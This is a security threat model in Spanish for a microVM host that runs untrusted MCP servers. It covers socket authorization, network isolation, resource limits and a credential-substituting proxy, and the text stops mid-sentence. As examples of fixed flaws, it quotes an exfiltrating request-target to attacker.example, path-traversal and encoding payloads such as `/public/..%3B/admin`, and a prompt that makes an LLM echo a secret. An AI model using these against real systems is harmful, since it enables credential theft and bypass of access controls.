# Modelo de amenaza

> **Reporting a vulnerability:** report it privately from the repository's **Security**
> tab → **Report a vulnerability** (GitHub Private Vulnerability Reporting), not in a
> public issue. The threat model below is written in Spanish; its last section,
> [«Reportar una vulnerabilidad»](#reportar-una-vulnerabilidad), says the same.

kindling existe para alojar **servidores MCP de terceros** invocados por un modelo. No se
sabe de antemano qué código va dentro, así que la premisa es:

> **El invitado es hostil.** Todo lo demás se deriva de ahí.

Lo que se protege es el host y la red de casa. Lo que hay dentro de una microVM se considera
perdido de antemano.

## Barreras, de fuera hacia dentro

### 1. El daemon no escucha en la red

`kling daemon` sirve **solo** en un socket Unix con permisos `0660`. Controlar microVMs
equivale a root en el host: puede montar discos arbitrarios y arrancar kernels arbitrarios.
Exponerlo por TCP sería repetir el error que ha costado a Docker una década de servidores
comprometidos.

El socket nace en un directorio privado (`0700`) junto al de destino, con `0660` y cedido
al usuario de `-socket-user` (o al de `sudo`) y a su grupo principal, y se renombra a su
sitio: el `chmod` y el `chown` no siguen un enlace que alguien ponga en la ruta mientras
el daemon arranca, y no hay un instante en que tenga los permisos del umask. Si otros
pueden escribir en el directorio del socket (sin sticky bit), el daemon lo avisa: podrían
cambiarlo por uno suyo.

El acceso remoto es **SSH y nada más**: `ssh host kling dial-stdio`. La autenticación es la
de SSH; kindling no inventa credenciales propias.

**Autorización por operación** ([docs/authz.md](docs/authz.md)). Sin política, quien alcanza
el socket manda sobre todo. Con `/etc/kling/authz.json` (o `kling daemon -authz`), el daemon
lee quién está al otro lado del socket con `SO_PEERCRED` (Linux) o `LOCAL_PEERCRED` (macOS)
—por SSH, el usuario remoto, que es quien lanza `dial-stdio`— y le da un rol: `admin` (todo),
`tenant:<nombre>` (solo las máquinas, snapshots y grafos con `kling.owner=<nombre>`, que pone
el daemon y el inquilino no puede fijar ni cambiar; lo ajeno responde 404) o ninguno (403). Un
único middleware decide por la acción que declara cada ruta; los listados y los eventos se
filtran por dueño. Volúmenes, carpetas del host, el store, construir imágenes y las métricas
del host son de admin. El fichero tiene que ser regular, de root o del usuario del daemon y no
escribible por otros; uno pedido que falta, o mal escrito, impide arrancar. root y el usuario
del daemon son siempre admin (pueden reescribir la política). Tokens de inquilino opcionales
(`KLING_AUTHZ_TOKEN`, guardados como sha256) que solo dan roles de inquilino. Cuotas por
inquilino opcionales (`quotas`: máquinas, memoria y disco lógico de lo que lleva su
`kling.owner`), que decide el manager en el mismo cerrojo en que da de alta la máquina:
dos creaciones a la vez no pasan las dos el tope; pasarse es un `429`.

Ese socket incluye `POST /machines/{ref}/guest`, que reenvía una petición HTTP al servidor
que corre dentro de una microVM. Es lo que permite importar un servicio desde un CLI remoto,
porque las IP de los invitados solo existen en la red del host. Amplía lo que puede hacer
quien alcance el socket, pero no por encima de lo que ya podía: quien controla el daemon
puede arrancar la máquina que quiera y hablarle igualmente. El proxy acota destino
—una máquina en marcha, un puerto, una ruta— y trunca la respuesta a 8 MiB para que un
invitado desbocado no agote la memoria del daemon.

### 2. Firecracker corre sin privilegios

El daemon necesita root para crear namespaces y dispositivos TAP. **El VMM no.** Firecracker
se lanza con `setpriv` bajo un usuario de servicio dedicado:

```
Uid:         999   999   999   999
Gid:         994   994   994   994
Groups:      103            (solo kvm)
CapEff:      0000000000000000
NoNewPrivs:  1
```

**Cero capacidades efectivas** y `no_new_privs`, así que un escape del VMM aterriza en un UID
sin permisos y sin forma de recuperarlos. El TAP se crea ya a nombre de ese usuario, para que
no necesite `CAP_NET_ADMIN` para abrirlo.

Cada microVM solo posee su propio directorio y su overlay. Lo que separa una de otra es la
jaula del jailer (11): todos los VMM comparten usuario, y con `KLING_JAILER=0` ese usuario
alcanza los directorios de todas. Las imágenes base y los snapshots
son de **solo lectura** para el VMM. Un volumen es de root (grupo del VMM, 0640) salvo mientras
una máquina lo tiene en escritura, que es en exclusiva: solo entonces es del usuario del VMM. Así
el VMM de quien lo monta `ro` no puede abrirlo en escritura; el dueño se cede por descriptor al
admitir al escritor y vuelve a root al pararlo, borrarlo, al fallar su arranque y al arrancar el
daemon.

### 3. La microVM no alcanza la red privada

Cada máquina vive en su propio namespace de red. La política por defecto es **sin salida**:

| Política | Efecto |
|---|---|
| `none` (por defecto) | La microVM solo responde a quien la invoca. No inicia nada. |
| `internet` | Sale a internet. **Nunca** a redes privadas. |
| `allowlist` | Solo salen los dominios declarados con `-allow` (resolver dinámico DNS→ipset). **Fail-closed**: lo no declarado, y todas las redes privadas, quedan bloqueados. |

Un valor de egress desconocido es un **error**, no una caída al modo más permisivo, y la
política viaja con el snapshot del servicio: reimportar o curar un servicio la conserva.

Hacia la microVM solo entran flujos nuevos que origina el host con su `HostIP` (daemon, CLI,
proxies, publicación `-p`): el FORWARD del netns descarta lo NEW por el veth con otro origen y
lo INVALID. Un contenedor Docker del host que llegara directo a los puertos de una microVM
deja de llegar; el camino soportado es `-p`, que **no sustituye** el acceso directo: solo
ata `127.0.0.1` del host, así que un contenedor Docker o un Pod del mismo host pierde el acceso
directo a los puertos de una máquina (`kling db`, `kling.ports`) y no lo recupera por `-p`
(el contenedor ve su propio loopback, no el del host). Es el precio de que ningún contenedor
del host alcance una máquina por la red del netns; quien lo necesite publica el puerto
con `-p` y llega a él por la dirección del host que corresponda (p. ej. `host.docker.internal`
solo si el puerto escucha ahí), sabiendo que `-p` solo ata `127.0.0.1`. Estrechar el egress y `Teardown` borran además las
entradas de conntrack del host con el NSIP de origen o destino, para que un flujo abierto no se
recoja de nuevo ni lo herede la máquina que reutilice el índice. Los nombres DNS bloqueados que
se muestran al operador se limitan a `[a-z0-9._-]`.

El resolver de `allowlist` está acotado (en Linux; en macOS, desde §22, también el DNS de
`kling-vz`, en todos los modos): como máximo 32 consultas a la vez y ~200/s (ráfaga
400) por microVM; por encima de eso responde SERVFAIL en el sitio, sin abrir un socket al
upstream ni lanzar el `ip netns exec ... ipset add` que sembraría la ruta. Antes, un
invitado que repitiera una consulta A miles de veces por segundo hacía que el host abriera
igual número de sockets y forkeara igual número de procesos — un DoS del host, no de la
microVM. La respuesta del upstream también se valida (id de transacción y pregunta) antes de
sembrar el ipset con ella, para que una respuesta falsificada no abra una ruta que nadie
declaró. En Linux el id que va al upstream lo saca el host de `crypto/rand`, no es el que
eligió el invitado (que lo recibe de vuelta en su respuesta): conocer el id ya no ayuda a
colar una respuesta falsa.

Lo que siembra el resolver también está acotado, y el reparto de la red con las demás
máquinas (Linux):

- El ipset de cada máquina tiene `maxelem 8192`; de cada respuesta se siembran como mucho
  16 registros A, con el TTL recortado a 3600 s. Un set lleno, o cualquier otro error que
  el kernel conteste por netlink, no cae a lanzar `ipset` por cada consulta.
- Con `internet` y `allowlist`, los paquetes nuevos de una máquina hacia una misma IP se
  cortan por encima de 300/s (`hashlimit`, módulo `xt_hashlimit`); en cualquier modo, una
  máquina abre como mucho 1000 conexiones nuevas por segundo en total (ráfaga 2000), y su
  netns acorta los plazos de conntrack de UDP sin respuesta y de `SYN_SENT` (10 y 30 s),
  para que un invitado no llene la tabla de conntrack del host. El ritmo no acota el
  total (una conexión establecida y abandonada vive días en conntrack), así que además
  cada máquina tiene a la vez como mucho 4096 conexiones (`connlimit`, módulo
  `xt_connlimit`). El host rastrea los mismos flujos con sus plazos por defecto: en el
  peor caso una máquina deja unas 16 000 entradas en su tabla, y el daemon avisa al
  arrancar si `nf_conntrack_max` baja de 65 536.
- Los servicios del lado host (resolver de la allowlist, proxies de credenciales, de
  Postgres y MySQL, aristas de grafo) solo se alcanzan por el veth de **esa** máquina
  (`-m addrtype --limit-iface-in`): desde el netns de otra, no.
- El netns de cada máquina descarta lo que el invitado mande a cualquier IPv4 del host
  salvo la de su veth, y cada arranque de red comprueba que las reglas INPUT del host
  siguen ahí y las repone si un `ufw reload` o un `firewalld --reload` las quitó. La lista
  de IPs del host se lee en cada arranque de red: una dirección que el host gane después
  (DHCP) la cubre solo la regla de INPUT. En macOS, `kling-vz` relee las IPs del Mac cada
  30 s, así que tras cambiar de red hay una ventana de hasta 30 s en la que la dirección
  nueva no está en la lista.

Bloqueado siempre, incluso con `internet`:

```
10.0.0.0/8        privada
172.16.0.0/12     privada
192.168.0.0/16    privada — aquí vive la LAN de casa
169.254.0.0/16    link-local y metadatos de cloud
127.0.0.0/8       loopback del host
100.64.0.0/10     CGNAT
```

Verificado **desde dentro del invitado**, no desde el host:

```
RESULTADO 192.168.2.100: BLOQUEADO      (host Proxmox)
RESULTADO 192.168.2.1:   BLOQUEADO      (router de casa)
RESULTADO 10.10.10.1:    BLOQUEADO      (túnel WireGuard)
RESULTADO 169.254.169.254: BLOQUEADO    (metadatos de cloud)
RESULTADO 1.1.1.1:       ALCANZABLE
```

> **Cómo verificar esto de verdad.** Un `ip netns exec ... ping` mide el *namespace*, no la
> microVM: ese tráfico nunca pasa por `tap0` y por tanto no toca las reglas. La única prueba
> válida es ejecutar el comando **dentro del invitado**, por la consola serie. Nos costó dos
> falsos positivos aprenderlo.

**Lo que esta lista no ve: el NAT de vuelta del router (hairpin).** Con `internet`, la IP
pública de la red donde está el host es una dirección pública más: no está en ningún rango
de arriba ni es una IP de las interfaces del host (vive en el router). Si el router hace
NAT de vuelta y tiene puertos redirigidos hacia la LAN, el invitado alcanza esos servicios
por la IP pública como los alcanzaría cualquiera desde internet, aunque la LAN esté
bloqueada. Con `allowlist` pasa lo mismo si un dominio permitido resuelve a esa IP. Lo
mitiga no publicar en el router nada que no deba ver internet (es lo mismo que ya se le
expone), apagar el NAT de vuelta del router, o usar `none` o `allowlist` sin dominios que
apunten a la red propia. kindling no intenta descubrir la IP pública del host.

**IPv6: cerrado, no solo ausente.** Todo lo de arriba (ipset, iptables, resolver dinámico)
es IPv4. Durante un diagnóstico en el lab real comprobamos que hoy no hay fuga v6 posible,
pero por una razón incidental: el host tiene `net.ipv6.conf.all.forwarding=0` de fábrica, no
por ninguna configuración de kindling, y `ip6tables` está vacío (policy `ACCEPT` en todas las
cadenas). Si ese valor del kernel cambiara algún día, no había nada en el código que
impidiera la fuga. Se cerró en dos capas independientes, ninguna depende de la otra:

1. `ipv6.disable=1` en la línea de arranque del invitado (`internal/net/net.go`, `BootArg`):
   el módulo IPv6 del kernel del invitado no carga, así que no hay ni siquiera una dirección
   link-local. Solo cubre arranques **en frío** — un snapshot dorado ya congelado no relee la
   línea de arranque al restaurar y sigue con el IPv6 que tenía al congelarse. Los dorados
   congelados desde este cambio lo saben (`guest_ipv6_off` en su meta) y los anteriores lo
   avisan solos al instanciarse; ver más abajo, en "Lo que NO está resuelto".
2. `applyIPv6Barrier` en el namespace del host (`internal/net/firewall.go`), aplicada en los
   **tres** modos de egress (`none`, `internet`, `allowlist`) y también en snapshots
   restaurados, no solo en arranques en frío: `sysctl disable_ipv6=1` en `tap0`, en el veth
   del namespace y en `all`/`default`, más `ip6tables FORWARD DROP` para lo que entre por
   `tap0` como cinturón adicional. Si `ip6tables` no está instalado en el host se avisa por
   log y se sigue sin fallar: la capa de `sysctl` es la que de verdad cierra el paso y no
   depende de ese binario.

**Excepción declarada por la imagen: `guest_ipv6_stack`.** Una receta con
`"guest_ipv6_stack": true` cambia la capa 1 por `ipv6.disable_ipv6=1`: el módulo IPv6
carga (hay sockets `AF_INET6`) pero ninguna interfaz arranca con IPv6, ni link-local. Es
para software que no escucha sin ellos: el `adbd` de Android solo abre `[::]:5555`, y el
`IpClient` de su `eth0` falla en bucle y le borra la IPv4 (prototipo Android, 29-09-2026).
El invitado, como root, puede encender IPv6 en una interfaz suya; la capa 2 no cambia y es
la que cierra el paso. Sus dorados quedan con `guest_ipv6_off` en false (dicen la verdad)
y no avisan al instanciarse, porque es lo declarado.

En macOS (`kling-vz`) no hace falta nada de esto: `egress.IsBlockedIP` ya trata cualquier
dirección que no sea IPv4 como bloqueada, porque el invitado nunca ha tenido IPv6 en ese
backend.

### 4. Una microVM no puede degradar a las demás

- **Caudal acotado** por dispositivo: 128 MiB/s de disco y 16 MiB/s de red (`daemon.net_mibps`,
  hasta 10240; 256 en una máquina con carpetas), con limitadores de Firecracker.
- **Techo de CPU por máquina** con su propio cgroup (`-cpu-pct`, 50% de un core por
  defecto): un invitado en bucle no se come el host.
- **Tope de máquinas** (`MaxMachines = 256`) para que un cliente comprometido no agote el host.
- **RAM fija** por microVM; el invitado no puede pedir más. Y el VMM tampoco: su cgroup
  lleva `memory.max` (la RAM del invitado, o su techo `-mem-max`, más 64 MiB y 1/16 para
  el propio Firecracker y lo que KVM le cobra) y `pids.max` (128). Medido en el
  laboratorio con un Postgres de 512 MiB: recién arrancado, el cgroup ocupa 183 MiB; con
  el invitado llenando toda su RAM, ~500 MiB de un techo de 608, sin un solo evento
  `max` ni `oom`, y freeze y thaw siguen igual. `memory.max` no cuenta el swap: en un
  host con swap, `memory.swap.max` lleva el mismo techo, así que el VMM puede ir al swap
  bajo presión pero no sin límite (sin contabilidad de swap en el kernel no hay ni swap
  que acotar por cgroup). Si el host no delega los controladores `memory` o `pids`,
  queda solo el techo de CPU y el daemon avisa al arrancar de cuál falta.
- En el gateway, **cuotas por token/tenant**: varios clientes sobre un mismo token se
  reparten la capacidad en vez de matarse de hambre.
- **Consola serie acotada**: `firecracker.log` rota en el sitio (sin recrear el fichero, el
  VMM sigue escribiendo en el mismo descriptor) al pasar de 16 MiB, conservando el último
  1 MiB en `firecracker.log.1`. Un invitado que inunde su propia consola ya no puede llenar
  el disco del host; antes el fichero crecía sin tope mientras la microVM viviera.
  `kling logs` lee como mucho 4 MiB desde el final y nunca devuelve más de 10 000 líneas,
  con independencia de lo que pida `-tail`.

### 5. Aleatoriedad

Las instancias que restauran del mismo snapshot **clonan el estado del generador de
aleatoriedad** del invitado. Es un problema documentado por AWS: dos herramientas podrían
generar las mismas claves TLS.

Mitigación: cada microVM lleva un **virtio-rng**, y el kernel invitado tiene
`CONFIG_VMGENID=y`, así que detecta que viene de un snapshot y vuelve a sembrar su pool.

> El dispositivo de entropía debe estar presente **antes** de congelar: tras cargar un
> snapshot ya no se pueden añadir dispositivos.

Eso vale en Linux con Firecracker. En macOS, Virtualization.framework **no tiene VMGenID**:
dos réplicas del mismo snapshot devolvían los mismos bytes de `getrandom()` —el smoke test
del gateway vio `Mcp-Session-Id` idénticos en microVMs independientes— y el reloj de pared
seguía en la hora del volcado. Desde v0.9.1, en los dos sistemas, el daemon llama tras cada
restauración a `POST /resync` del agente con la hora del host y 64 bytes de `crypto/rand`;
el agente pone el reloj, mezcla la entropía acreditándola (`RNDADDENTROPY`) y fuerza la
resiembra (`RNDRESEEDCRNG`) antes de que la máquina se entregue.

Quién puede llamar a `/resync`: quien alcanza el puerto del agente. Eso es el host —el
daemon y los clientes de su socket, que ya mandan sobre todo— y **no** otros invitados (la
red privada y el loopback del host están bloqueados, ver 3). El propio invitado tampoco gana
nada: ya es root dentro. Lo que sí la alcanzaría es un proxy que reenvíe rutas de terceros al
puerto del agente, como el gateway de kindling-mcp; por eso `pkg/guest` exporta
`IsControlPath` y el gateway corta `/resync`, `/volume/*`, `/exec`, `/files` y `/dns`. Aun
así el agente valida: cuerpo de 4 KiB como mucho, entre 32 y 512 bytes de entropía y una hora
plausible. Mezclar bytes conocidos no resta entropía al pool (el kernel los combina con un
hash), así que lo peor que podría hacer un llamante indebido es mover el reloj.

Lo que no arregla: el estado aleatorio que un proceso ya sacó al espacio de usuario antes del
snapshot —el DRBG de OpenSSL de un `node` en marcha, el `random` de Python— sigue siendo el
mismo en todas las réplicas. Por eso los identificadores que importan para enrutar no se
toman del invitado: el gateway acuña los suyos (kindling-mcp v0.4).

### 6. Validación de entradas

Los nombres de snapshot llegan por la URL y se usan para construir rutas. Se validan contra
`^[a-zA-Z0-9][a-zA-Z0-9._-]{0,63}$` en **todos** los caminos —crear, leer y borrar— y no
solo al crear: un `../../etc` saldría del directorio de datos.

### 7. Secretos y credenciales

- **Un snapshot congelado nunca lleva secretos dentro.** Los secretos comunes se
  inyectan vía MMDS en la microVM **viva** (`kling machine secret`), y una máquina que
  los ha recibido **ya no puede congelarse** — se impone, no se aconseja. Los secretos
  por sesión de MMDS están retirados (ver punto 9 en "Lo que NO está resuelto").
- **El gateway no reenvía su propio token** ni al invitado ni a URLs de terceros: un
  servidor MCP comprometido no se lleva la credencial del agregador.
- **Las imágenes no son world-readable.** Contienen los ficheros `-env` de cada
  servicio; van con `chown` al usuario del servicio y permisos `0640`/`0750`.
- **La integridad de un dorado se comprueba** (sha256 de sus ficheros) antes de
  instanciarlo; el veredicto se recuerda y se re-verifica si tamaño o fecha cambian.
- **Un secreto por MMDS lo lee el invitado.** El almacén MMDS lo puede leer cualquier
  proceso root de dentro, y el servidor MCP corre como root: MMDS evita que el secreto
  acabe en un snapshot, no que el código hostil lo lea y lo saque por un dominio
  permitido.
- **Firma SigV4** (S3 y compatibles, `docs/s3-sigv4.md`): una credencial `sigv4` no cambia un
  marcador, descarta la firma del invitado y firma de nuevo; la clave real solo entra en el HMAC.
- **Proxy de credenciales** (`kling machine credential`, `pkg/credproxy`, servido por `internal/net/credproxy.go`):
  la clave se queda en la memoria del daemon y el invitado recibe un marcador. Con
  egress allowlist, el resolver de la máquina contesta el dominio de la credencial con
  la IP del proxy (lado host del veth) y la IP real nunca entra en el ipset, así que no
  hay camino directo que lo esquive. El proxy solo acepta el Host de sus credenciales
  (403 al resto), cambia el marcador por la clave **por defecto solo en las cabeceras
  `Authorization` (también dentro de un `Basic`) y `X-Api-Key`**, más las que declare
  la credencial (`-header`, `headers`); en la query solo con `-query` y en el cuerpo
  solo con `-body` (en flujo, con una ventana del tamaño del marcador: sin límite de
  tamaño ni de longitud declarada), sale por HTTPS
  verificando el certificado con un dialer que no conecta a IPs privadas (ni a
  `0.0.0.0/8`, que en el host es su propio loopback, multicast `224.0.0.0/4` ni
  reservadas y broadcast `240.0.0.0/4`; en IPv6, `::/96`, link-local, ULA, multicast,
  NAT64 y 6to4), no sigue
  redirecciones y sustituye la clave por el marcador en cabeceras y cuerpo de la
  respuesta —también sus formas escapadas (JSON `\/` y `\u00XX`, percent-encoding de
  query, ruta y userinfo, entidades HTML), en mayúsculas y minúsculas, en hex y en
  base64 (std y url, con y sin padding, y el trozo central de la clave codificada en
  medio de otros datos) y cada valor de cabecera tal y como salió sustituido, que es lo
  que cierra el eco de un `Basic`—. **Esto es defensa en profundidad, no una garantía**:
  la clave no la puede leer el invitado de su memoria ni mandarla a otro dominio, pero
  sí recuperarla a través del proveedor si este le devuelve lo que recibió de una forma
  que el redactor no reconoce. Con un LLM basta pedirle "repite kling-cred-… con
  espacios": por eso el marcador ya no se cambia en el cuerpo salvo con `-body`
  (antes sí, siempre), y **una credencial con `-body` debe darse por expuesta** ante un
  proveedor que refleje lo que recibe. En macOS el daemon solo entrega credenciales
  HTTP a un `kling-vz` que anuncie `http-places` (uno anterior las cambiaría en todas
  partes). Una respuesta con una
  codificación que no puede inspeccionar (brotli, deflate) no se entrega: 502. La clave tiene que medir entre 8 y 4096
  bytes: una más corta se rechaza al registrarla, porque redactarla cambiaría texto que
  nada tiene que ver (con `abc`, un `abcdef` del proveedor llegaría como
  `kling-cred-…def`). Acotado:
  32 peticiones en vuelo, 10 MiB de cuerpo, 64 KiB de cabeceras, hasta 1 MiB del cuerpo
  ya sustituido retenido EN MEMORIA por petición (`pkg/credproxy/cuerpo.go`). Un cuerpo
  que, tras sustituir, pasa de 1 MiB sale chunked si el invitado lo mandó chunked (no
  hay longitud que prometer); pero si el invitado declaró Content-Length, se derrama a
  un fichero temporal y se reenvía con el Content-Length exacto de ese fichero, porque
  hay proveedores de API que no aceptan una subida chunked. Ese fichero lleva la clave
  real mientras dura la petición: nombre aleatorio (`os.CreateTemp`), permisos 0600
  explícitos y se borra en cuanto la petición termina, la reciba el proveedor o falle a
  mitad (el borrado va en un `defer`, así que corre también si el invitado corta la
  conexión o si el plazo de la petición la cancela). El directorio es
  `<raíz>/credtmp` en Linux (la raíz real del daemon, la de `-root`, que se le pasa al
  proxy al arrancar) y `credtmp/` del directorio de la máquina en macOS (dentro de lo
  que el perfil de `kling-vz` deja escribir): 0700, y al arrancar se borran los
  temporales que dejó un proceso muerto a mitad de una petición. **Nunca `/tmp`**: antes
  el directorio salía de la variable `KLING_ROOT`, que el daemon no tiene en su entorno
  (recibe `-root`), así que en la instalación normal el fichero con la clave caía en
  `os.TempDir()` y ahí se quedaba si el daemon moría de golpe. Si el directorio no se
  puede preparar, el proxy no escribe a disco: ese cuerpo sale chunked. Plazos:
  60 s hasta las cabeceras de la respuesta, 120 s de inactividad
  (cada byte en cualquier sentido los renueva, también el plazo de la conexión del
  invitado) y un techo de 15 min por petición: un stream largo de un LLM pasa, y un
  invitado que gotea bytes para retener una plaza no la retiene más de 15 min. Un corte
  aborta la conexión, así que el invitado ve un error y no una respuesta truncada que
  parezca completa.
- **La salida va siempre al Host de la credencial.** La URL hacia el proveedor se
  monta por campos (`https`, el Host con el que se eligió la credencial, la ruta y la
  query), nunca pegando el request-target del invitado tras el host. Antes un
  request-target opaco (`GET http:@attacker.example/x` con `Host: api.stripe.com`)
  salía hacia `https://api.stripe.com@attacker.example/x`: la clave, ya sustituida en
  las cabeceras, iba al atacante con TLS verificado contra él y sin pasar por la
  allowlist. Ahora se rechaza con 400, sin leer el cuerpo ni abrir la salida, todo
  request-target que no sea una ruta absoluta o el absolute-form `http(s)` del mismo
  Host: opaco, con usuario (`http://u@host/`), con otro esquema, hacia otro host o que
  no empiece por `/` (`OPTIONS *`). CONNECT sigue siendo un 405.
- **Permisos por método y ruta** (`-allow-request 'GET /v1/balance'`, `Allow` en la API):
  una credencial con permisos solo se sustituye en las peticiones que casan. Si ninguna
  credencial del Host casa, el proxy responde 403 y cierra la conexión sin leer el
  cuerpo ni abrir la salida. El método se compara exacto, contra una lista fija sin
  CONNECT ni TRACE. La ruta se decodifica y se normaliza con `path.Clean` antes de
  compararla (`/v1/../admin` y `/v1/%2e%2e/admin` valen `/admin`), y lo que se reenvía
  al proveedor es esa ruta normalizada: el proveedor ve lo mismo que se comprobó. Los
  patrones se validan al guardar: tienen que estar limpios, `*` no cruza `/` y `**` solo
  puede ir como último segmento. Con la lista vacía todo está permitido, igual que
  antes; un almacén cifrado sin `Allow` se sigue leyendo así. `Allow` viaja igual en
  macOS: `PUT /kling/credentials` lo lleva y `kling-credproxy` (o, con un `kling-vz`
  anterior, el propio `kling-vz`) lo aplica con el mismo `pkg/credproxy`, no una
  reimplementación aparte.
  El 80 y el 443 de la IP del proxy van al proxy: un `https://dominio` desde dentro
  muere en el acto (3 ms medidos) en vez de esperar al plazo del SDK.
- **Rutas ambiguas, rechazadas antes de normalizar.** Con alguna credencial del dominio
  con `Allow`, el proxy mira la ruta CRUDA (`r.URL.EscapedPath()`, antes de decodificar)
  y responde 403 —sin leer el cuerpo ni abrir la salida— si lleva algo que un proveedor
  podría interpretar distinto de como lo hace `path.Clean`: una barra o un punto
  codificados (`%2F`, `%5C`, `%2E`), una barra invertida literal, una barra doble, un
  parámetro de ruta con `;` (tipo `;jsessionid=`), o un segmento `.`/`..` sin decodificar.
  Y después mira la ruta decodificada una vez, que es la que sale al proveedor: un `;`
  codificado (`%3B`), un `%` que quede tras decodificar (doble codificación, `%252e`),
  una barra invertida, una barra doble, un carácter de control o un segmento `.`/`..`
  también son 403. Antes `%3B` se colaba: `/public/..%3B/admin` casaba con
  `GET /public/**` y salía como `/public/..;/admin`, que Tomcat o Spring leen como
  `/admin`.
  No intenta adivinar qué haría el proveedor con eso: rechaza la ambigüedad en vez de
  arriesgarse a firmar una petición para una ruta que nunca se comprobó de verdad. Sin
  ninguna credencial con `Allow` esto no se mira, igual que antes de este cambio.
- **Registro de auditoría: metadatos del tráfico en disco** (`kling machine audit`,
  `GET /machines/{ref}/credaudit`, `pkg/credproxy/auditoria.go`). Cada petición que
  llega al proxy, también cada rechazo, deja una línea JSON en
  un fichero JSONL por máquina (0600, abierto con `O_APPEND`; dónde, abajo): hora, método, host,
  ruta, estado, motivo, si fue una denegación de política, los nombres (`Env`) de las
  credenciales que se sustituyeron de verdad, bytes y duración. **Esto es nuevo en
  disco**: antes el proxy no dejaba rastro de qué pedía el invitado; ahora queda qué
  endpoints de qué dominios usó y cuándo. Lo que NO se escribe nunca: la clave, el
  marcador, cabeceras, cuerpos, el contenido de la query (solo si la había) ni el texto
  de un error del proveedor. La ruta va normalizada y enmascarada: un segmento con un
  marcador (`kling-cred-`, sin mirar mayúsculas) o con cualquier forma escapada de
  alguna clave de la máquina sale como `:cred` (se busca en la ruta entera antes de
  partirla, por si la clave lleva `/`), uno de 32 o más caracteres de base64url/hex
  como `:tok`, los caracteres de control y los bytes que no son UTF-8 como `?` (la ruta
  llega decodificada y se lee en un terminal: nada de secuencias de escape del
  invitado), y la ruta se corta a 256 bytes (el host a 253). Rota a 4 MiB por
  generaciones (`.1`, `.2`, `.3`; `daemon.credaudit_max_mib` y
  `daemon.credaudit_generations`, o `KLING_CREDAUDIT=MIB:N`), así que ocupa como mucho
  ~16 MiB por máquina por defecto (unas 80 000 peticiones). Lo que se cae de la
  generación más antigua **también se cuenta**: sus líneas, y los descartados que
  llevaban, se suman a `dropped` (y a `rotated`) del primer registro del fichero
  nuevo. Antes había una sola generación de 1 MiB y la rotación pisaba el `.1` sin
  contar nada: de 20 000 peticiones quedaban 9 185 con `dropped=0`. `commit` y `fork`
  no lo copian y `rm` lo borra (todas las generaciones). La escritura no bloquea la petición: va por
  una cola de 1024 registros a una sola goroutine; con la cola llena el registro se
  descarta y se cuenta, y la cuenta viaja en el campo `dropped` del siguiente (o en una
  línea propia), nunca en silencio. **En Linux lo escribe el daemon (root) en
  `<root>/audit/<id>.jsonl`**, un directorio 0700 de root fuera del directorio de la
  máquina (`internal/machine/credaudit.go`). Antes vivía en `machines/<id>/`, que es
  del usuario sin privilegios del VMM: un Firecracker comprometido no podía leerlo ni
  desviar la escritura (`O_NOFOLLOW`, solo ficheros regulares), pero sí borrarlo,
  truncarlo o cambiarlo por otro, justo el registro que lo vigila. Ahora no lo alcanza.
  Al arrancar, el daemon migra los registros viejos: copia el contenido (con
  `O_NOFOLLOW`, solo si es un fichero regular con un único enlace; si no, lo descarta
  sin leerlo) a un fichero nuevo creado con `O_EXCL`, y borra el viejo; si ya hay uno
  nuevo, manda ese. Lo migrado vale lo que valía: estuvo en un directorio que el VMM
  podía tocar. También borra los registros de máquinas que ya no existen, y `rm` borra
  el de la suya. Si `<root>/audit` no se puede preparar (un enlace o un fichero en su
  sitio, otro dueño), el proxy no escribe registro y el daemon lo avisa: nunca vuelve
  al directorio del VMM. En macOS lo escribe el proxy aparte de la máquina
  (`kling-credproxy`, ver abajo) en su propio subdirectorio
  (`machines/<id>/credproxy/credaudit.jsonl`), donde el perfil de `kling-vz` le niega
  escribir, y lo lee el daemon, sin seguir enlaces y solo con un único enlace. Lo que
  atiende el propio `kling-vz` (aristas link, puentes al host y las negativas de su
  proxy sin claves) va a `machines/<id>/vmmaudit.jsonl`, y el daemon mezcla los dos
  por hora; de ese (y del `credaudit.jsonl` que dejaban los `kling-vz` anteriores),
  una línea que diga haber usado una credencial después de que la máquina tuviera el
  proxy aparte no se cuenta: quien usa las claves desde entonces es el proxy.
  El rechazo fuera de allowlist en macOS es ahora del propio proxy
  (`credproxy.Options.Enabled`), para que también quede en el registro.
- **Las credenciales viven cifradas en el host, nunca en un snapshot.** El marcador
  no es un secreto (la capacidad es la red del netns de esa máquina hacia su proxy, y
  el proxy sustituye por dominio, no por marcador), así que una máquina con
  credenciales se congela y se ramifica como cualquier otra. La clave se guarda en
  `machines/<id>/credentials.enc` (AES-256-GCM, clave derivada por HKDF de
  `secrets/snapshot.key`, id de máquina como dato autenticado, 0600) y en
  `secrets/credentials/<plantilla>.enc` para las de plantilla; `commit` no copia ese
  fichero, `rm` lo borra con el directorio, y `state.json`, eventos y logs solo llevan
  dominios. Tras un reinicio del daemon `reconcile` rehace proxy y resolver desde el
  almacén; tras un thaw se rehacen y se reponen los marcadores en MMDS. Verificado
  desde dentro del invitado en el lab (`scripts/90-e2e.sh`, secciones 7 y 7b).
- **En macOS (backend vz) el proxy vive en un proceso aparte por máquina,
  `kling-credproxy`, y la clave solo en él** (#80, `docs/proxy-macos-separado.md`). No
  hay veth ni resolver en el host: el DNS lo contesta cada `kling-vz` dentro de la pila
  de red gVisor de su máquina, con la pasarela (172.16.0.1, TTL 30) para el dominio con
  credencial, sin reenviar ni sembrar la IP real, y AAAA vacío. Cada conexión del
  invitado a pasarela:80 (y, con credenciales de base de datos, a sus otros puertos) la
  recoge `kling-vz` antes de la política de salida y la pasa por un socket Unix al
  `kling-credproxy` de su máquina, con una cabecera fija de 4 bytes (versión y puerto);
  el 443 de la pasarela no tiene listener y muere con un RST. El proxy (el mismo
  `pkg/credproxy`) solo atiende en allowlist o con todas las credenciales hacia otra
  máquina, y ese modo **se lo dice el daemon, no `kling-vz`** (403 en otro modo aunque
  el invitado conecte a mano, y queda en su registro); su lookup usa el mismo upstream
  que el invitado y descarta lo que la red del Mac nunca deja alcanzar: 0.0.0.0/8 (que
  en macOS llega a localhost), multicast, reservadas y las IPs del propio Mac.
  - **Un proceso por máquina con credenciales**, que lanza el daemon al entregarlas
    (`internal/machine/credproxy_vz.go`); las máquinas sin credenciales no tienen. Vive
    lo que su VMM: lo vigila con kqueue y sale en cuanto muere, así que stop, freeze y
    rm se lo llevan también con el daemon caído; tras un thaw o un start el daemon
    lanza otro y le vuelve a dar las claves antes de que el invitado corra. Un reinicio
    del daemon no lo toca: lo readopta por su socket.
  - **Dos sockets 0600 en `machines/<id>/credproxy/`** (un directorio 0700 que crea el
    daemon). `api.sock`: el daemon le da el modo de salida y las credenciales; el proxy
